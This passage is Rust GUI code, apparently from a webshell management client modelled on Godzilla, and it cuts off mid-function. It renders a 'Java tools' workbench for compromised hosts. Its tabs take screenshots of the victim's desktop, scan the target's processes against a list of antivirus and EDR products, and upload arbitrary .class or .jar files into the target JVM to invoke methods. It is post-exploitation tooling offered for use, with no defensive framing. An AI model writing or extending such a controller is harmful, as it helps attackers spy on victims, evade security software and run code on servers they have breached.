//! RuntimeTools: JavaToolsTab, JvmChildProcessTab, and CSharpToolsTab with desktop density.

use std::path::{Path, PathBuf};
use std::time::Instant;

use base64::Engine;
use egui::{
    Align, CornerRadius, FontId, Frame, Id, Key, Layout, Margin, Modifiers, RichText, Sense,
    Stroke, Ui, Vec2,
};
use serde_json::{json, Value};

use crate::backend::{PendingResult, PluginExecuteResponse};
use crate::ui::components::{
    error_banner, format_bytes, ghost_button, hline, paint_icon, primary_button, secondary_button,
    status_badge, truncate_middle, underline_tab, BadgeTone, CodeLang, IconKind,
};
use crate::ui::state::{DesktopAppState, LogLevel, WorkbenchTab};
use crate::ui::theme::{metrics, semibold_font_for, Palette};
use crate::ui::workbench::common::{
    build_module_params, extract_task_id, numbered_workbench_code_area_with_lang,
    parse_json_object, pretty_json, render_result_area_with_meta, split_two_panes_resizable,
    take_tab_refresh, workbench_toolbar, ResultAreaSpec, SplitPaneSpec,
};
use crate::ui::workbench::post_ex::{
    form_input, form_label, format_console_result, plugin_form_strip, render_code_editor_panel,
    render_console_pane, render_title_bar,
};

fn format_json_in_place(raw: &mut String, err_slot: &mut Option<String>) {
    match parse_json_object(raw) {
        Ok(val) => {
            *raw = pretty_json(&val);
            *err_slot = None;
        }
        Err(e) => {
            *err_slot = Some(e);
        }
    }
}

/// L1 lightweight `×` clear button: `text_muted` at rest, `palette.danger` on hover, no fill.
fn compact_clear_x_button(ui: &mut Ui, palette: &Palette, tip: &str) -> egui::Response {
    let (rect, resp) = ui.allocate_exact_size(Vec2::splat(20.0), Sense::click());
    if ui.is_rect_visible(rect) {
        let fg = if resp.hovered() {
            palette.danger
        } else {
            palette.text_muted
        };
        let galley = ui.fonts(|f| {
            f.layout_no_wrap("×".to_string(), FontId::proportional(metrics::FONT_LG), fg)
        });
        let pos = egui::pos2(
            rect.center().x - galley.size().x * 0.5,
            rect.center().y - galley.size().y * 0.5,
        );
        ui.painter().galley(pos, galley, fg);
    }
    resp.on_hover_text(tip)
}

/// Compact truncated file chip (filename truncated + hover full path + formatted byte size + `×`).
fn render_compact_file_chip(
    ui: &mut Ui,
    palette: &Palette,
    path: &mut String,
    file_size: &mut Option<u64>,
) {
    if path.is_empty() {
        return;
    }
    if file_size.is_none() {
        *file_size = std::fs::metadata(&*path).ok().map(|m| m.len());
    }
    let full_path = path.clone();
    let file_name = Path::new(&full_path)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(full_path.as_str());
    let max_chars = ((ui.available_width() - 108.0) / 7.5).clamp(10.0, 34.0) as usize;
    let short_name = truncate_middle(file_name, max_chars);

    let mut clear_clicked = false;
    Frame::NONE
        .fill(palette.bg_elevated)
        .stroke(Stroke::new(metrics::STROKE_UI, palette.border))
        .corner_radius(CornerRadius::same(metrics::RADIUS_CTRL))
        .inner_margin(Margin::symmetric(6, 3))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.horizontal(|ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                paint_icon(ui, IconKind::File, 13.0, palette.accent);
                ui.label(
                    RichText::new(short_name)
                        .size(metrics::FONT_SM)
                        .color(palette.text_primary),
                )
                .on_hover_text(&full_path);
                if let Some(sz) = *file_size {
                    ui.label(
                        RichText::new(format_bytes(sz))
                            .monospace()
                            .size(metrics::FONT_SM)
                            .color(palette.text_muted),
                    );
                }
                ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                    if compact_clear_x_button(ui, palette, "清除文件").clicked() {
                        clear_clicked = true;
                    }
                });
            });
        });

    if clear_clicked {
        path.clear();
        *file_size = None;
    }
}

fn render_left_config_pane(
    ui: &mut Ui,
    palette: &Palette,
    id_salt: (&str, &str),
    avail_h: f32,
    add_contents: impl FnOnce(&mut Ui),
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            let inner_h = (avail_h - 16.0).max(1.0);
            ui.set_min_height(inner_h);
            egui::ScrollArea::vertical()
                .id_salt(id_salt)
                .max_height(inner_h)
                .auto_shrink([false, false])
                .show(ui, |ui| {
                    ui.spacing_mut().item_spacing = Vec2::new(6.0, 6.0);
                    add_contents(ui);
                });
        });
}

#[allow(clippy::too_many_arguments)]
fn render_right_output_pane(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    id_salt: &str,
    title: &str,
    loading: bool,
    task_id: Option<&str>,
    elapsed_ms: Option<u64>,
    extra_meta: Option<&str>,
    avail_h: f32,
    output: &mut String,
    error: &mut Option<String>,
) {
    Frame::NONE
        .fill(palette.bg_surface)
        .inner_margin(Margin::ZERO)
        .show(ui, |ui| {
            let w = ui.available_width();
            if w.is_finite() && w > 0.0 {
                ui.set_min_width(w);
            }
            ui.set_min_height(avail_h.max(1.0));
            let reserve = if error.is_some() { 68.0 } else { 30.0 };
            render_result_area_with_meta(
                ui,
                state,
                ResultAreaSpec {
                    id_salt,
                    title,
                    loading,
                    task_id,
                    max_height: (avail_h - reserve).max(120.0),
                },
                elapsed_ms,
                extra_meta,
                output,
                error,
            );
        });
}

// ---------------------------------------------------------------------------
// JavaToolsTab: Godzilla-style Java plugin workbench (Modules / Screen / ClassLoader)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum JavaSubTab {
    Screen,
    AvScan,
    ClassLoader,
}

struct ScreenShot {
    width: u32,
    height: u32,
    png_b64: String,
    rgba: Vec<u8>,
    texture: Option<egui::TextureHandle>,
}

impl ScreenShot {
    fn from_png_b64(b64: &str) -> Option<Self> {
        let cleaned: String = b64.chars().filter(|c| !c.is_whitespace()).collect();
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(cleaned.as_bytes())
            .ok()?;
        let img = image::load_from_memory(&bytes).ok()?.to_rgba8();
        let (width, height) = img.dimensions();
        if width == 0 || height == 0 {
            return None;
        }
        Some(Self {
            width,
            height,
            png_b64: b64.trim().to_string(),
            rgba: img.into_raw(),
            texture: None,
        })
    }

    fn ensure_texture(&mut self, ctx: &egui::Context) {
        if self.texture.is_none() {
            let color = egui::ColorImage::from_rgba_unmultiplied(
                [self.width as usize, self.height as usize],
                &self.rgba,
            );
            self.texture = Some(ctx.load_texture(
                format!("wsnext_shot_{}x{}", self.width, self.height),
                color,
                egui::TextureOptions::LINEAR,
            ));
        }
    }

    fn save_png_dialog(&self) -> Option<Result<String, String>> {
        let path = rfd::FileDialog::new()
            .add_filter("PNG 图片", &["png"])
            .set_file_name("screenshot.png")
            .save_file()?;
        let cleaned: String = self
            .png_b64
            .chars()
            .filter(|c| !c.is_whitespace())
            .collect();
        let bytes = match base64::engine::general_purpose::STANDARD.decode(cleaned.as_bytes()) {
            Ok(b) => b,
            Err(e) => return Some(Err(format!("解码截图 PNG 失败: {e}"))),
        };
        match std::fs::write(&path, bytes) {
            Ok(()) => Some(Ok(path.display().to_string())),
            Err(e) => Some(Err(format!("写入截图失败: {e}"))),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum JavaAction {
    ScreenCapture,
    AvScan,
    ClassLoad,
    ClassRun,
}

struct JavaToolsState {
    sub_tab: JavaSubTab,
    console: String,
    raw: String,
    show_raw: bool,
    shot: Option<ScreenShot>,
    av_console: String,
    av_raw: String,
    av_show_raw: bool,
    av_last_meta: Option<String>,
    cl_path: String,
    cl_class_name: String,
    cl_method: String,
    cl_args_json: String,
    cl_console: String,
    cl_raw: String,
    cl_show_raw: bool,
    cl_last_meta: Option<String>,
    pending: Option<PendingResult<Value>>,
    pending_op: String,
    started_at: Option<Instant>,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
}

impl Default for JavaToolsState {
    fn default() -> Self {
        Self {
            sub_tab: JavaSubTab::Screen,
            console: String::new(),
            raw: String::new(),
            show_raw: false,
            shot: None,
            av_console: String::new(),
            av_raw: String::new(),
            av_show_raw: false,
            av_last_meta: None,
            cl_path: String::new(),
            cl_class_name: String::new(),
            cl_method: "run".to_string(),
            cl_args_json: "{}".to_string(),
            cl_console: String::new(),
            cl_raw: String::new(),
            cl_show_raw: false,
            cl_last_meta: None,
            pending: None,
            pending_op: String::new(),
            started_at: None,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
        }
    }
}

pub(crate) fn class_name_from_class_bytes(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 10 || !bytes.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]) {
        return None;
    }
    let cp_u2 = |pos: &mut usize| -> Option<u16> {
        let end = pos.checked_add(2)?;
        if end > bytes.len() {
            return None;
        }
        let v = u16::from_be_bytes([bytes[*pos], bytes[*pos + 1]]);
        *pos = end;
        Some(v)
    };
    let mut pos = 8usize;
    let cp_count = cp_u2(&mut pos)? as usize;
    if cp_count == 0 {
        return None;
    }
    let mut utf8: Vec<Option<String>> = vec![None; cp_count];
    let mut class_names: Vec<u16> = vec![0; cp_count];
    let mut i = 1usize;
    while i < cp_count {
        let tag = *bytes.get(pos)?;
        pos += 1;
        match tag {
            1 => {
                let len = cp_u2(&mut pos)? as usize;
                let end = pos.checked_add(len)?;
                if end > bytes.len() {
                    return None;
                }
                let text = String::from_utf8_lossy(&bytes[pos..end]).to_string();
                utf8[i] = Some(text);
                pos = end;
            }
            3 | 4 => {
                pos = pos.checked_add(4)?;
            }
            5 | 6 => {
                pos = pos.checked_add(8)?;
                i += 1;
            }
            7 => {
                class_names[i] = cp_u2(&mut pos)?;
            }
            8 | 16 | 19 | 20 => {
                pos = pos.checked_add(2)?;
            }
            9 | 10 | 11 | 12 | 17 | 18 => {
                pos = pos.checked_add(4)?;
            }
            15 => {
                pos = pos.checked_add(3)?;
            }
            _ => return None,
        }
        if pos > bytes.len() {
            return None;
        }
        i += 1;
    }
    let _access = cp_u2(&mut pos)?;
    let this_class = cp_u2(&mut pos)? as usize;
    let name_idx = *class_names.get(this_class)? as usize;
    let name = utf8.get(name_idx)?.clone()?;
    Some(name.replace('/', "."))
}

fn autofill_class_name_from_path(st: &mut JavaToolsState) {
    let path = st.cl_path.trim().to_string();
    if path.is_empty() {
        return;
    }
    if let Ok(bytes) = std::fs::read(&path) {
        if let Some(name) = class_name_from_class_bytes(&bytes) {
            st.cl_class_name = name;
            return;
        }
    }
    if st.cl_class_name.trim().is_empty() && path.to_ascii_lowercase().ends_with(".class") {
        if let Some(stem) = Path::new(&path).file_stem().and_then(|s| s.to_str()) {
            st.cl_class_name = stem.to_string();
        }
    }
}

fn read_classloader_file(path: &str) -> Result<(Vec<u8>, bool), String> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return Err("请选择 .class 或 .jar 文件".to_string());
    }
    let bytes = std::fs::read(trimmed).map_err(|e| format!("读取文件失败: {e}"))?;
    if bytes.is_empty() {
        return Err("文件内容为空".to_string());
    }
    let is_jar = bytes.starts_with(b"PK");
    let is_class = bytes.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]);
    if !is_jar && !is_class {
        return Err("不是有效的 .class（CAFEBABE）或 .jar（ZIP）文件".to_string());
    }
    Ok((bytes, is_jar))
}

fn classloader_file_badge(ui: &Ui, path: &str) -> Option<(String, BadgeTone)> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return None;
    }
    let key = Id::new(("cl_file_badge", trimmed));
    if let Some(cached) = ui.ctx().data(|d| d.get_temp::<(String, BadgeTone)>(key)) {
        return Some(cached);
    }
    let meta = std::fs::metadata(trimmed).ok()?;
    if !meta.is_file() {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    let (label, tone) = if lower.ends_with(".jar") {
        (
            format!("JAR · {}", format_bytes(meta.len())),
            BadgeTone::Info,
        )
    } else if lower.ends_with(".class") {
        (
            format!("CLASS · {}", format_bytes(meta.len())),
            BadgeTone::Info,
        )
    } else {
        (
            format!("FILE · {}", format_bytes(meta.len())),
            BadgeTone::Neutral,
        )
    };
    let out = (label, tone);
    ui.ctx().data_mut(|d| d.insert_temp(key, out.clone()));
    Some(out)
}

fn render_shot_image(ui: &mut Ui, palette: &Palette, shot: &ScreenShot, height: f32) {
    let Some(tex) = shot.texture.as_ref() else {
        return;
    };
    let avail_w = ui.available_width().max(64.0);
    let box_h = height.max(64.0);
    let scale = (avail_w / shot.width as f32).min(box_h / shot.height as f32);
    let scale = if scale.is_finite() && scale > 0.0 {
        scale
    } else {
        0.1
    };
    let disp = Vec2::new(
        (shot.width as f32 * scale).max(1.0),
        (shot.height as f32 * scale).max(1.0),
    );
    ui.allocate_ui_with_layout(
        Vec2::new(avail_w, box_h),
        Layout::top_down(Align::Center),
        |ui| {
            ui.add_space(((box_h - disp.y) * 0.5).max(0.0));
            let (rect, _) = ui.allocate_exact_size(disp, Sense::hover());
            ui.painter().rect_filled(
                rect.expand(1.0),
                CornerRadius::same(metrics::RADIUS_INSET),
                palette.border,
            );
            ui.painter().image(
                tex.id(),
                rect,
                egui::Rect::from_min_max(egui::pos2(0.0, 0.0), egui::pos2(1.0, 1.0)),
                egui::Color32::WHITE,
            );
        },
    );
}

fn render_java_console_pane(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
    kind: &str,
    height: f32,
) {
    let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        match kind {
            "classloader" => (
                st.pending.is_some(),
                st.last_task_id.clone(),
                st.last_elapsed_ms,
                st.cl_last_meta.clone(),
                std::mem::take(&mut st.cl_console),
                std::mem::take(&mut st.cl_raw),
                st.cl_show_raw,
                st.error.take(),
            ),
            "avscan" => (
                st.pending.is_some(),
                st.last_task_id.clone(),
                st.last_elapsed_ms,
                st.av_last_meta.clone(),
                std::mem::take(&mut st.av_console),
                std::mem::take(&mut st.av_raw),
                st.av_show_raw,
                st.error.take(),
            ),
            _ => (
                st.pending.is_some(),
                st.last_task_id.clone(),
                st.last_elapsed_ms,
                st.last_meta.clone(),
                std::mem::take(&mut st.console),
                std::mem::take(&mut st.raw),
                st.show_raw,
                st.error.take(),
            ),
        }
    };
    render_console_pane(
        ui,
        palette,
        state,
        &format!("java_{kind}_out_{shell_id}"),
        loading,
        tid.as_deref(),
        elapsed,
        meta.as_deref(),
        height,
        &mut console,
        &mut raw,
        &mut show_raw,
        &mut err,
    );
    let st = state
        .workbench_store
        .get_or_default::<JavaToolsState>(shell_id);
    match kind {
        "classloader" => {
            st.cl_console = console;
            st.cl_raw = raw;
            st.cl_show_raw = show_raw;
            st.error = err;
        }
        "avscan" => {
            st.av_console = console;
            st.av_raw = raw;
            st.av_show_raw = show_raw;
            st.error = err;
        }
        _ => {
            st.console = console;
            st.raw = raw;
            st.show_raw = show_raw;
            st.error = err;
        }
    }
}

fn render_java_avscan_body(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
) {
    plugin_form_strip(ui, palette, |ui| {
        ui.label(
            RichText::new(
                "说明: 枚举目标系统进程（Windows tasklist / Linux /proc），按内置杀软与 EDR 特征库匹配，识别 360、火绒、腾讯管家、Defender、奇安信、深信服、CrowdStrike 等安全软件；点击右上角「开始扫描」。",
            )
            .size(metrics::FONT_XS)
            .color(palette.text_muted),
        );
    });
    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            render_java_console_pane(ui, palette, state, shell_id, "avscan", console_h);
        });
}

fn render_java_screen_body(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
) {
    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let avail_h = ui.available_height().max(240.0);
            let (has_shot, has_raw, show_raw, has_console) = {
                let st = state
                    .workbench_store
                    .get_or_default::<JavaToolsState>(shell_id);
                (
                    st.shot.is_some(),
                    !st.raw.is_empty(),
                    st.show_raw,
                    !st.console.trim().is_empty(),
                )
            };
            if show_raw && has_raw {
                render_java_console_pane(ui, palette, state, shell_id, "module", avail_h);
                return;
            }
            if let Some(err) = state
                .workbench_store
                .get_or_default::<JavaToolsState>(shell_id)
                .error
                .clone()
            {
                if error_banner(ui, palette, &err) {
                    let st = state
                        .workbench_store
                        .get_or_default::<JavaToolsState>(shell_id);
                    st.error = None;
                }
                ui.add_space(4.0);
            }
            if !has_shot {
                if has_console || has_raw {
                    render_java_console_pane(ui, palette, state, shell_id, "module", avail_h);
                    return;
                }
                let box_h = ui.available_height().max(160.0);
                let w = ui.available_width().max(120.0);
                Frame::NONE
                    .fill(palette.bg_surface)
                    .stroke(Stroke::new(metrics::STROKE_UI, palette.border))
                    .inner_margin(Margin::symmetric(10, 8))
                    .show(ui, |ui| {
                        ui.set_min_size(Vec2::new(w - 20.0, box_h - 16.0));
                        ui.allocate_ui_with_layout(
                            Vec2::new((w - 20.0).max(100.0), (box_h - 34.0).max(80.0)),
                            Layout::top_down(Align::Center),
                            |ui| {
                                ui.add_space(((box_h - 110.0) * 0.5).max(8.0));
                                paint_icon(ui, IconKind::Info, 24.0, palette.text_muted);
                                ui.add_space(8.0);
                                ui.label(
                                    RichText::new("点击右上角「截取屏幕」获取目标桌面截图")
                                        .size(metrics::FONT_SM)
                                        .color(palette.text_primary),
                                );
                                ui.add_space(4.0);
                                ui.label(
                                    RichText::new(
                                        "目标进程需运行在带桌面会话的用户下（非 Session 0 / headless 服务）",
                                    )
                                    .size(metrics::FONT_XS)
                                    .color(palette.text_muted),
                                );
                            },
                        );
                    });
                return;
            }
            let dims = {
                let st = state
                    .workbench_store
                    .get_or_default::<JavaToolsState>(shell_id);
                if let Some(shot) = st.shot.as_mut() {
                    shot.ensure_texture(ui.ctx());
                    format!("{}x{}", shot.width, shot.height)
                } else {
                    String::new()
                }
            };
            let header_top = ui.cursor().top();
            let mut want_save = false;
            let mut toggle_raw = false;
            render_title_bar(
                ui,
                palette,
                "screen · 屏幕截图",
                Some((dims.as_str(), BadgeTone::Info)),
                |ui| {
                    if secondary_button(ui, palette, "保存 PNG").clicked() {
                        want_save = true;
                    }
                    if has_raw && secondary_button(ui, palette, "原始 JSON").clicked() {
                        toggle_raw = true;
                    }
                },
            );
            hline(ui, palette);
            let used = (ui.cursor().top() - header_top).max(0.0);
            let img_h = (avail_h - used - 8.0).max(120.0);
            if want_save {
                let outcome = {
                    let st = state
                        .workbench_store
                        .get_or_default::<JavaToolsState>(shell_id);
                    st.shot.as_ref().and_then(|s| s.save_png_dialog())
                };
                if let Some(res) = outcome {
                    match res {
                        Ok(path) => state.toast_info(format!("截图已保存: {path}")),
                        Err(e) => state.toast_error(e),
                    }
                }
            }
            {
                let st = state
                    .workbench_store
                    .get_or_default::<JavaToolsState>(shell_id);
                if let Some(shot) = st.shot.as_mut() {
                    render_shot_image(ui, palette, shot, img_h);
                }
            }
            if toggle_raw {
                let st = state
                    .workbench_store
                    .get_or_default::<JavaToolsState>(shell_id);
                st.show_raw = true;
            }
        });
}

fn render_java_classloader_body(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
) {
    {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        if st.cl_class_name.trim().is_empty()
            && st.cl_path.trim().to_ascii_lowercase().ends_with(".class")
        {
            autofill_class_name_from_path(st);
        }
        let mut picked: Option<String> = None;
        plugin_form_strip(ui, palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, palette, "Class / Jar 文件:");
                form_input(ui, &mut st.cl_path, 330.0, "选择或输入 .class / .jar 路径");
                if secondary_button(ui, palette, "选择文件").clicked() {
                    if let Some(p) = rfd::FileDialog::new()
                        .add_filter("Java Class / Jar", &["class", "jar"])
                        .pick_file()
                    {
                        picked = Some(p.display().to_string());
                    }
                }
                if st.cl_path.trim().is_empty() {
                    status_badge(ui, palette, "未选择文件", BadgeTone::Neutral);
                } else if let Some((label, tone)) = classloader_file_badge(ui, &st.cl_path) {
                    status_badge(ui, palette, &label, tone);
                }
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, palette, "类名:");
                form_input(
                    ui,
                    &mut st.cl_class_name,
                    260.0,
                    "选择 .class 后自动识别，如 demo.Greeter",
                );
                form_label(ui, palette, "方法:");
                form_input(ui, &mut st.cl_method, 130.0, "run");
                ui.label(
                    RichText::new("静态/实例方法均可；无参、Map、String 或顺序参数")
                        .size(metrics::FONT_XS)
                        .color(palette.text_muted),
                );
            });
            ui.label(
                RichText::new(
                    "说明: 加载任意 .class / .jar 到目标 JVM（独立 ClassLoader）并调用指定方法；执行期间捕获 System.out / System.err 作为控制台回显。",
                )
                .size(metrics::FONT_XS)
                .color(palette.text_muted),
            );
        });
        if let Some(path) = picked {
            st.cl_path = path;
            autofill_class_name_from_path(st);
        }
    }
    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let avail_h = ui.available_height().max(260.0);
            let args_h = ((avail_h - 8.0) * 0.26).max(96.0);
            let console_h = (avail_h - args_h - 8.0).max(140.0);
            let mut args_json = {
                let st = state
                    .workbench_store
                    .get_or_default::<JavaToolsState>(shell_id);
                std::mem::take(&mut st.cl_args_json)
            };
            let mut example_clicked = false;
            render_code_editor_panel(
                ui,
                palette,
                &format!("cl_args_{shell_id}"),
                "args (JSON)",
                None,
                args_h,
                &mut args_json,
                "{\n  \"arg\": \"hello\"\n}",
                |ui| {
                    if secondary_button(ui, palette, "填入示例").clicked() {
                        example_clicked = true;
                    }
                },
            );
            {
                let st = state
                    .workbench_store
                    .get_or_default::<JavaToolsState>(shell_id);
                if example_clicked {
                    args_json = "{\n  \"arg\": \"hello\"\n}".to_string();
                }
                st.cl_args_json = args_json;
            }
            ui.add_space(8.0);
            render_java_console_pane(ui, palette, state, shell_id, "classloader", console_h);
        });
}

pub fn render_java(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette_owned = state.palette();
    let palette = &palette_owned;
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::JavaTools);
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let is_java = runtime_lower.contains("java") || runtime_lower.contains("jsp");
    {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        if !is_java && st.sub_tab == JavaSubTab::ClassLoader {
            st.sub_tab = JavaSubTab::Screen;
        }
    }

    let mut action: Option<JavaAction> = None;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            let op = st.pending_op.clone();
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    let is_screen = op == "screen";
                    if let Some(b64) = v.get("imageBase64").and_then(Value::as_str) {
                        if let Some(shot) = ScreenShot::from_png_b64(b64) {
                            st.shot = Some(shot);
                        } else if is_screen {
                            st.shot = None;
                        }
                    } else if is_screen {
                        st.shot = None;
                    }
                    if op == "classloader.load" || op == "classloader.invoke" {
                        st.cl_raw = pretty_json(&v);
                        st.cl_console = format_console_result("classloader", &v);
                        st.cl_show_raw = false;
                    } else if op == "screen" {
                        st.raw = pretty_json(&v);
                        st.console = format_console_result("screen", &v);
                        st.show_raw = false;
                    } else if op == "avscan" {
                        st.av_raw = pretty_json(&v);
                        st.av_console = format_console_result("avscan", &v);
                        st.av_show_raw = false;
                    }
                }
                Err(e) => {
                    let prefix = if op.starts_with("classloader") {
                        "类加载调用失败"
                    } else if op == "screen" {
                        "屏幕截图失败"
                    } else {
                        "杀软识别失败"
                    };
                    let msg = format!("{prefix}: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, sub_tab_now) = {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        (st.pending.is_some(), st.sub_tab)
    };
    if !loading_now && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter)) {
        action = Some(match sub_tab_now {
            JavaSubTab::Screen => JavaAction::ScreenCapture,
            JavaSubTab::AvScan => JavaAction::AvScan,
            JavaSubTab::ClassLoader => {
                if is_java {
                    JavaAction::ClassRun
                } else {
                    JavaAction::ScreenCapture
                }
            }
        });
    }

    workbench_toolbar(ui, palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            let mut tabs: Vec<(JavaSubTab, &str)> = vec![
                (JavaSubTab::Screen, "屏幕截图"),
                (JavaSubTab::AvScan, "杀软识别"),
            ];
            if is_java {
                tabs.push((JavaSubTab::ClassLoader, "ClassLoader 类加载"));
            }
            for (tab, label) in tabs {
                if underline_tab(ui, palette, label, st.sub_tab == tab).clicked() {
                    st.sub_tab = tab;
                }
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                if loading {
                    if secondary_button(ui, palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                } else {
                    match st.sub_tab {
                        JavaSubTab::Screen => {
                            if primary_button(ui, palette, "截取屏幕").clicked() {
                                action = Some(JavaAction::ScreenCapture);
                            }
                        }
                        JavaSubTab::AvScan => {
                            if primary_button(ui, palette, "开始扫描 (Ctrl+Enter)").clicked() {
                                action = Some(JavaAction::AvScan);
                            }
                        }
                        JavaSubTab::ClassLoader => {
                            if primary_button(ui, palette, "执行 (Run)")
                                .on_hover_text("调用类方法 (Ctrl+Enter)")
                                .clicked()
                            {
                                action = Some(JavaAction::ClassRun);
                            }
                            if secondary_button(ui, palette, "加载 (Load)")
                                .on_hover_text("仅加载定义类 / jar 到目标 JVM")
                                .clicked()
                            {
                                action = Some(JavaAction::ClassLoad);
                            }
                        }
                    }
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<JavaToolsState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let sub_tab = state
        .workbench_store
        .get_or_default::<JavaToolsState>(shell_id)
        .sub_tab;
    match sub_tab {
        JavaSubTab::Screen => render_java_screen_body(ui, palette, state, shell_id),
        JavaSubTab::AvScan => render_java_avscan_body(ui, palette, state, shell_id),
        JavaSubTab::ClassLoader => render_java_classloader_body(ui, palette, state, shell_id),
    }

    let Some(act) = action else {
        return;
    };
    let st = state
        .workbench_store
        .get_or_default::<JavaToolsState>(shell_id);
    if st.pending.is_some() {
        return;
    }
    match act {
        JavaAction::AvScan => {
            st.error = None;
            st.av_last_meta = Some("avscan.scan".to_string());
            st.pending_op = "avscan".to_string();
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "avscan",
                build_module_params("scan", json!({})),
            ));
        }
        JavaAction::ScreenCapture => {
            st.error = None;
            st.last_meta = Some("screen.capture".to_string());
            st.pending_op = "screen".to_string();
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "screen",
                build_module_params("capture", json!({})),
            ));
        }
        JavaAction::ClassLoad => match read_classloader_file(&st.cl_path) {
            Ok((bytes, is_jar)) => {
                let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                let method = if is_jar { "loadJar" } else { "define" };
                let mut args = json!({ "loaderId": "default" });
                if is_jar {
                    args["jarBase64"] = Value::String(b64);
                } else {
                    args["classBase64"] = Value::String(b64);
                    let class_name = st.cl_class_name.trim();
                    if !class_name.is_empty() {
                        args["className"] = Value::String(class_name.to_string());
                    }
                }
                st.error = None;
                st.cl_last_meta = Some(format!("classloader.{method}"));
                st.pending_op = "classloader.load".to_string();
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "classloader",
                    build_module_params(method, args),
                ));
            }
            Err(e) => st.error = Some(e),
        },
        JavaAction::ClassRun => {
            let class_name = st.cl_class_name.trim().to_string();
            if class_name.is_empty() {
                st.error = Some("请填写类名（选择 .class 文件后会自动识别）".to_string());
                return;
            }
            let call_args = match parse_json_object(&st.cl_args_json) {
                Ok(Value::Object(map)) => map,
                Ok(_) => {
                    st.error = Some("args 必须是 JSON 对象".to_string());
                    return;
                }
                Err(e) => {
                    st.error = Some(e);
                    return;
                }
            };
            let file = if st.cl_path.trim().is_empty() {
                Ok(None)
            } else {
                read_classloader_file(&st.cl_path).map(Some)
            };
            let (bytes, is_jar) = match file {
                Ok(Some(v)) => v,
                Ok(None) => (Vec::new(), false),
                Err(e) => {
                    st.error = Some(e);
                    return;
                }
            };
            let method = {
                let m = st.cl_method.trim();
                if m.is_empty() {
                    "run"
                } else {
                    m
                }
            };
            let mut args = json!({
                "loaderId": "default",
                "className": class_name,
                "method": method,
                "args": Value::Object(call_args),
            });
            if !bytes.is_empty() {
                let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
